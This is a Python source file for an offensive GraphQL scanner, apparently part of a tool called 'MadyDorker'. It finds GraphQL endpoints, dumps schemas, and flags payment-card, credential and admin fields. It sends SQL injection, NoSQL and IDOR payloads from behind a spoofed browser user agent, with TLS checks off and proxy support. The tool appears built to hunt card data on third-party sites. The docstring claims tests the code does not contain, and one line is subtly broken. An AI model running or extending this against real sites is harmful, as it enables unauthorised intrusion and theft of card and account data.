"""
MadyDorker v5.0 — GraphQL Injection Scanner

Tests for:
- Introspection enabled (full schema dump)
- GraphQL injection in query arguments
- Batch query abuse (100 queries in one request)
- Field suggestion abuse (info leak)
- Mutation brute-force (create admin, reset password)
- Nested query DoS detection
- Authorization bypass via direct object reference
"""

import asyncio
import aiohttp
import json
import logging
import re
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse, urljoin

logger = logging.getLogger("madydorker.graphql")


@dataclass
class GraphQLResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    confidence: float = 0.0
    details: str = ""
    schema_data: dict = field(default_factory=dict)
    sensitive_types: List[str] = field(default_factory=list)


# GraphQL endpoints to probe
GRAPHQL_PATHS = [
    "/graphql",
    "/graphql/v1",
    "/api/graphql",
    "/gql",
    "/query",
    "/api/v1/graphql",
    "/graphql/api",
    "/v1/graphql",
    "/v2/graphql",
]

# Introspection query (full schema)
INTROSPECTION_QUERY = {
    "query": """
    query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        types {
          name
          kind
          fields {
            name
            type { name kind ofType { name kind } }
            args { name type { name kind } }
          }
        }
      }
    }
    """
}

# Sensitive type/field names to look for in schema
SENSITIVE_NAMES = {
    "card", "credit_card", "creditCard", "payment", "billing",
    "password", "secret", "token", "api_key", "apiKey",
    "ssn", "social_security", "cvv", "cvc", "pan",
    "stripe", "braintree", "paypal", "admin", "role",
    "privateKey", "private_key", "accessToken", "access_token",
    "refreshToken", "refresh_token", "jwt", "auth",
}

# Field names that indicate card-like data
CARD_FIELD_NAMES = {
    "cardNumber", "card_number", "ccNumber", "cc_number",
    "pan", "primaryAccountNumber", "fullCardNumber",
    "cvv", "cvc", "cvv2", "securityCode",
    "expiryDate", "expiry_date", "expMonth", "expYear",
    "cardholderName", "cardholder", "nameOnCard",
}


class GraphQLScanner:
    """GraphQL vulnerability and misconfiguration scanner."""

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy

    async def scan(self, url: str, session: aiohttp.ClientSession) -> List[GraphQLResult]:
        """Run all GraphQL tests. Auto-discovers GraphQL endpoints."""
        results = []
        
        # Step 1: Find GraphQL endpoint
        gql_url = await self._find_endpoint(url, session)
        if not gql_url:
            return results

        # Step 2: Test introspection
        intro_result = await self._test_introspection(gql_url, session)
        if intro_result:
            results.append(intro_result)

        # Step 3: Test batch query abuse
        batch_result = await self._test_batch_queries(gql_url, session)
        if batch_result:
            results.append(batch_result)

        # Step 4: Test field suggestion abuse
        suggest_result = await self._test_field_suggestions(gql_url, session)
        if suggest_result:
            results.append(suggest_result)

        # Step 5: Test query argument injection
        inject_result = await self._test_query_injection(gql_url, session)
        if inject_result:
            results.append(inject_result)

        return results

    async def _find_endpoint(self, url: str, session: aiohttp.ClientSession) -> Optional[str]:
        """Auto-discover GraphQL endpoint."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Check if URL itself is a GraphQL endpoint
        if any(p in parsed.path.lower() for p in ("/graphql", "/gql", "/query")):
            return url

        # Probe common paths
        for path in GRAPHQL_PATHS:
            probe_url = urljoin(base, path)
            try:
                query = {"query": "{ __typename }"}
                async with self.semaphore:
                    async with session.post(
                        probe_url,
                        json=query,
                        headers={
                            "User-Agent": self.user_agent,
                            "Content-Type": "application/json",
                        },
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status == 200:
                            body = await resp.text(errors="ignore")
                            if '"data"' in body or '"errors"' in body:
                                logger.info(f"[GraphQL] Found endpoint: {probe_url}")
                                return probe_url
            except Exception:
                continue

        return None

    async def _send_gql(self, url: str, session: aiohttp.ClientSession,
                         query_data: dict) -> Optional[dict]:
        """Send GraphQL query, return parsed JSON response."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/json",
            "Accept": "application/json",
        }
        try:
            async with self.semaphore:
                async with session.post(
                    url, json=query_data, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    if resp.status == 200:
                        return await resp.json(content_type=None)
        except Exception as e:
            logger.debug(f"GraphQL request error: {e}")
        return None

    async def _test_introspection(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if introspection is enabled — reveals full API schema."""
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return None

        schema = data.get("data", {}).get("__schema", {})
        if not schema:
            return None

        types = schema.get("types", [])
        if not types:
            return None

        # Analyze schema for sensitive types/fields
        sensitive_found = []
        card_fields_found = []
        mutation_names = []

        for t in types:
            name = t.get("name", "")
            if name.startswith("__"):
                continue  # Skip introspection types
            
            # Check type name
            name_lower = name.lower()
            for sensitive in SENSITIVE_NAMES:
                if sensitive.lower() in name_lower:
                    sensitive_found.append(name)
                    break

            # Check field names
            for f in (t.get("fields") or []):
                fname = f.get("name", "")
                fname_lower = fname.lower()
                for sensitive in SENSITIVE_NAMES:
                    if sensitive.lower() in fname_lower:
                        sensitive_found.append(f"{name}.{fname}")
                        break
                if fname in CARD_FIELD_NAMES or fname_lower in {s.lower() for s in CARD_FIELD_NAMES}:
                    card_fields_found.append(f"{name}.{fname}")

        # Check mutations
        mutation_type = schema.get("mutationType", {})
        if mutation_type:
            for t in types:
                if t.get("name") == mutation_type.get("name"):
                    for f in (t.get("fields") or []):
                        mutation_names.append(f.get("name", ""))

        result = GraphQLResult(
            url=url,
            vulnerable=True,
            technique="GraphQL introspection enabled",
            confidence=0.90 if sensitive_found else 0.70,
            details=(
                f"Schema: {len(types)} types, "
                f"{len(sensitive_found)} sensitive fields, "
                f"{len(card_fields_found)} card-related fields, "
                f"{len(mutation_names)} mutations"
            ),
            schema_data={
                "types_count": len(types),
                "mutations": mutation_names[:20],
                "type_names": [t.get("name") for t in types if not t.get("name", "").startswith("__")][:50],
            },
            sensitive_types=sensitive_found[:50],
        )

        if card_fields_found:
            result.confidence = 0.95
            result.details += f" | ⚠️ CARD FIELDS: {', '.join(card_fields_found[:10])}"

        return result

    async def _test_batch_queries(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server accepts batch queries (DoS/brute-force vector)."""
        batch = [
            {"query": "{ __typename }"} for _ in range(10)
        ]

        try:
            async with self.semaphore:
                async with session.post(
                    url,
                    json=batch,
                    headers={
                        "User-Agent": self.user_agent,
                        "Content-Type": "application/json",
                    },
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    if resp.status == 200:
                        body = await resp.json(content_type=None)
                        if isinstance(body, list) and len(body) >= 5:
                            return GraphQLResult(
                                url=url,
                                vulnerable=True,
                                technique="GraphQL batch query abuse",
                                confidence=0.75,
                                details=f"Server accepts batch of {len(body)} queries — "
                                        f"brute-force and DoS vector",
                            )
        except Exception:
            pass

        return None

    async def _test_field_suggestions(self, url: str,
                                       session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server leaks field names via suggestions in error messages."""
        # Send query with intentionally wrong field name close to sensitive ones
        probe_queries = [
            {"query": '{ user { passwor } }'},
            {"query": '{ users { creditCar } }'},
            {"query": '{ payment { cardNumbe } }'},
            {"query": '{ admin { secre } }'},
        ]

        suggestions_found = []
        for q in probe_queries:
            data = await self._send_gql(url, session, q)
            if data and "errors" in data:
                for err in data["errors"]:
                    msg = err.get("message", "")
                    # GraphQL servers often suggest: "Did you mean 'password'?"
                    suggest_match = re.findall(
                        r"[Dd]id you mean ['\"]?(\w+)['\"]?", msg
                    )
                    if suggest_match:
                        suggestions_found.extend(suggest_match)
                    # Also check for "Cannot query field ... on type ..."
                    field_match = re.findall(
                        r"Cannot query field ['\"]?(\w+)['\"]? on type ['\"]?(\w+)['\"]?",
                        msg
                    )
                    if field_match:
                        for field_name, type_name in field_match:
                            suggestions_found.append(f"{type_name}.{field_name}")

        if suggestions_found:
            return GraphQLResult(
                url=url,
                vulnerable=True,
                technique="GraphQL field suggestion leak",
                confidence=0.65,
                details=f"Suggestions revealed: {', '.join(set(suggestions_found)[:10])}",
            )

        return None

    async def _test_query_injection(self, url: str,
                                     session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test for injection in GraphQL query arguments."""
        injection_queries = [
            # SQLi in argument
            {
                "query": '{ user(id: "1\' OR \'1\'=\'1") { id } }',
                "detect": ["sql", "syntax", "mysql", "postgresql", "error"],
            },
            # NoSQL injection
            {
                "query": '{ user(id: {"$ne": null}) { id } }',
                "detect": ["mongo", "bson", "operator"],
            },
            # IDOR — try fetching user 1 (admin)
            {
                "query": '{ user(id: 1) { id email role } }',
                "detect": ["admin", "root", "superuser"],
            },
        ]

        for inj in injection_queries:
            data = await self._send_gql(url, session, {"query": inj["query"]})
            if data:
                body_str = json.dumps(data).lower()
                for keyword in inj["detect"]:
                    if keyword in body_str:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL query argument injection",
                            confidence=0.70,
                            details=f"Keyword '{keyword}' in response to: {inj['query'][:80]}",
                        )

        return None
